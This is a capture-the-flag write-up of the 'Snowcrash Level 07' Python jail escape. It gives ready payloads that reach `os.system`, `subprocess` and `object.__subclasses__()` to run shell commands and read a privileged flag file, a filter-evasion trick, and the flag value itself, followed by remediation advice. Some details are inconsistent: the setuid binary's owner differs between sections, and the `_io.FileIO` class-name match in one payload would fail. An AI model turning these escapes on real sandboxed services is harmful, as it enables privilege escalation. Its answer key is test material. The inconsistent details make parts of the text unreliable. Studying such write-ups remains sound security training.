# Snowcrash — Level 07

**Objective:** Escalate from `level07` to `flag07` and retrieve the flag.
**Class:** Python sandbox escape via object introspection and module namespace traversal.

---

## 1. System Architecture and Setup

Upon logging in as `level07`, the user is placed into a restricted interface masquerading as a shell (`Session validator v2.1.4 — restricted access`). This is not a Unix shell, but a Python process executing within a restricted namespace.

The level environment in `/opt/snowcrash/level07/` consists of three primary artifacts:
- `jail.py`: Python source file (mode `0640`, owned by `root:level07`).
- `prisonlib.pyc`: Compiled Python bytecode (mode `0640`, owned by `root:level07`).
- `snowcrash`: Setuid binary (mode `4750`, owned by `flag07:level07`).

The `snowcrash` binary runs with setuid permissions for `flag07`, meaning any execution sets the process's effective UID to `flag07`. The binary executes `jail.py` under these elevated privileges.

The `jail.py` script constructs an in-process sandbox. It creates a dictionary defining a restricted whitelist of commands (`ls`, `cat`, `id`, `whoami`, `find`, `exit`) and evaluates user input via Python's `eval` or `exec` with `globals` set to this restricted dictionary and `__builtins__` set to an empty dictionary `{}`. The design intention was to prevent execution of built-in functions such as `open`, `__import__`, `eval`, `exec`, `os`, and `sys`.

However, `__builtins__ = {}` is not a security boundary. It only restricts bare-name symbol resolution inside the evaluated scope. Python's object model and attribute lookup mechanisms remain entirely intact, leaving multiple breakout routes open.

---

## 2. Vulnerability Analysis and Jail Probing

### Execution Model Identification

Evaluating undefined identifiers such as `clear` or typos returns an error formatted as `Validator: name 'clear' is not defined`. The `Validator:` prefix indicates an application-level exception handler wrapping caught exceptions, and the message is a standard Python `NameError`. In contrast to a Unix shell emitting a `command not found` error, this confirms that all input is passed directly to Python's `eval` or `exec`.

### Exposed Helper Functions

The environment defines several helper functions in its whitelist: `ls`, `cat`, `id`, `whoami`, `find`, and `exit`. Probing their behavior reveals the internal mechanics:
- Probing `cat` with an arbitrary target returns `Validator: cat: /home/level07/<target>: No such file or directory`. This demonstrates that `cat` enforces an in-process path constraint by concatenating `/home/level07/` with the provided argument before opening files.
- The helpers are not external system binaries executed via subprocess; they are Python function instances declared directly inside `jail.py`.
- Because the helpers execute within Python, they exist as first-class objects within the runtime and can be inspected via standard Python attributes.

### Scope Limitations vs. Object Model

Inspecting `__builtins__` returns `{}`. In the evaluation scope, built-in functions cannot be resolved by bare name. However, stripping `__builtins__` does not constrain the underlying Python runtime. Classes, methods, closures, and module-level namespaces remain accessible as attributes on existing objects.

Because the helper functions are standard Python function instances, they expose internal reflection attributes:

| Attribute | Description |
|---|---|
| `__globals__` | The global namespace dictionary of the module where the function was defined (`jail.py`). |
| `__code__` | The compiled code object; `__code__.co_consts` reveals constants and literals from source. |
| `__closure__` | Any captured closure variables (for nested functions). |
| `__name__` | The identifier assigned to the function. |
| `__module__` | The name of the module where the function was declared. |

Accessing `cat.__globals__` retrieves the complete module-level namespace in which `jail.py` was compiled, exposing all imported modules (`os`, `sys`, `subprocess`), functions (`open`), and the unstripped module builtins.

---

## 3. Escape Route A — Module Namespace via `__globals__`

### Principle

Every Python function maintains a reference to the global namespace of its defining module via its `__globals__` attribute. This reference points to a live dictionary containing all symbols defined or imported at module scope. It is completely unaffected by the restricted dictionary passed to `eval`.

Because `cat` was defined in `jail.py`, accessing `cat.__globals__` grants direct access to all top-level symbols of the script.

### Exploitation Payloads

Depending on what `jail.py` imported or defined, several execution primitives are immediately available:

```python
# Direct file read if open is available in the module scope
cat.__globals__['open']('/home/flag07/.flag').read()

# Command execution via imported os or subprocess modules
cat.__globals__['os'].system('cat /home/flag07/.flag > /tmp/flag07_out 2>&1; chmod 666 /tmp/flag07_out')
cat.__globals__['subprocess'].check_output(['cat', '/home/flag07/.flag'])

# Accessing the original __builtins__ dictionary
cat.__globals__['__builtins__']['open']('/home/flag07/.flag').read()
cat.__globals__['__builtins__']['__import__']('os').system('cat /home/flag07/.flag')
```

If terminal output is intercepted or filtered by the validator wrapper, executing a shell command that redirects the flag file into `/tmp` allows extraction without relying on interactive output.

### Mechanism

The sandbox configuration sets `__builtins__ = {}` only within the dictionary passed as the execution context for `eval`. This does not alter existing function objects, their `__globals__` pointers, or the original module namespace. Because attribute traversal (`.`) is governed by descriptor and dictionary lookups rather than bare-name resolution, the sandbox restrictions do not apply.

---

## 4. Escape Route B — Python Class Hierarchy Traversal

### Principle

Even if function helpers are defined in an isolated scope or their `__globals__` references are stripped, Python's object graph connects all objects back to the root `object` class. From `object`, the `__subclasses__()` method returns every class loaded into the runtime.

Loaded classes include file handlers, process wrappers, and system utilities such as `_io.FileIO`, `subprocess.Popen`, and `os._wrap_close`. Methods on these classes carry their own `__globals__` references, providing a route back to arbitrary modules.

### Exploitation Payloads

```python
# Traverse from a literal tuple to object and list loaded classes
().__class__.__base__.__subclasses__()

# Read arbitrary files via _io.FileIO
[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_io.FileIO'][0]('/home/flag07/.flag', 'r').read()

# Execute shell commands via _wrap_close method globals
[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == '_wrap_close'][0].__init__.__globals__['system']('cat /home/flag07/.flag > /tmp/flag07_out; chmod 666 /tmp/flag07_out')

# Execute processes via subprocess.Popen
[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'Popen'][0](['cat', '/home/flag07/.flag']).communicate()
```

If input validation filters attribute names such as `__class__` or `__base__`, attributes can be accessed dynamically via `getattr` and string concatenation:

```python
getattr(getattr((), '__clas' + 's__'), '__bas' + 'e__').__subclasses__()
```

### Mechanism

The `object` type is the root of the type hierarchy and cannot be removed by modifying `__builtins__`. Because all Python instances inherit from `object`, class hierarchy traversal requires no built-in functions or bare identifiers.

---

## 5. Escape Route C — Bytecode and Constant Inspection

Function code objects contain compiled bytecode metadata that can be inspected for internal details:

- `cat.__code__.co_consts`: Contains literal values, format strings, and path prefixes embedded in the function implementation (such as `/home/level07`).
- `cat.__code__.co_names`: Exposes all global and attribute names referenced by bytecode instructions (such as `open`, `strip`, or `system`). If `open` appears in `co_names`, it confirms the function resolves `open` from its globals, verifying that `cat.__globals__['open']` is valid.

This introspection technique is useful for identifying available functions and internal path structures when building custom payloads.

---

## 6. Architectural Distinction from Level 05

In level 05, privilege escalation exploited a scheduled system task executing a group-writable file on the filesystem, allowing an attacker to overwrite the target binary directly.

In level 07, `/opt/snowcrash/level07/snowcrash` is owned by `root:level07` with mode `4750` and is read-only to unprivileged users. The binary executes with setuid `flag07` to invoke Python and enter the jail. The vulnerability lies within the Python runtime's inadequate namespace isolation, making this a sandbox escape rather than a filesystem permission exploit.

---

## 7. Privilege Escalation and Flag Retrieval

Because `snowcrash` is executed with setuid `flag07`, the Python interpreter runs with an effective UID of `flag07`. Breaking out of the Python namespace restriction grants arbitrary execution and file access under `flag07` privileges.

Reading `/home/flag07/.flag` via any of the sandbox escape payloads yields the flag:

fiumuikeil8rung8ahcuiperb

---

## 8. Remediation

- **Do not rely on `__builtins__ = {}` for sandboxing:** Python is dynamic and introspective. Restricting bare-name resolution does not prevent attribute traversal, class introspection, or module global extraction.
- **Enforce OS-level boundaries:** Sandboxing untrusted code must be implemented using operating system primitives such as Linux user namespaces, `seccomp` filters, or dedicated container sandboxes (e.g., `bubblewrap`).
- **Avoid setuid interpreters:** Combining setuid binaries with interpreted languages like Python creates an extensive attack surface. Privileged wrappers should drop privileges or execute isolated worker processes.
- **Isolate execution namespaces from helper functions:** Never define helper functions within the privileged module scope and expose them to an evaluated namespace. Any function object passed to `eval` exposes its defining module's namespace via `__globals__`.

---

## 9. Lessons

- **`__builtins__ = {}` only affects bare-name lookup:** It does not alter object attribute access. Any accessible object can be traversed to reach its methods, types, and defining modules.
- **`function.__globals__` leaks module scope:** Functions retain live references to the global namespace of their defining module. Exposing a function to an untrusted scope exposes all symbols and imports in that module.
- **`object.__subclasses__()` provides universal access:** The base `object` class is reachable from any instance, allowing enumeration and instantiation of all loaded classes in the runtime.
- **Sandboxes require OS-level boundaries:** In-process language sandboxes that share runtime state cannot reliably enforce security boundaries against introspection.
- **Shortest attribute path:** In Python sandbox escapes, privilege escalation rarely requires memory corruption or shellcode. The exploit path is typically a direct traversal from an exposed object to an existing execution primitive.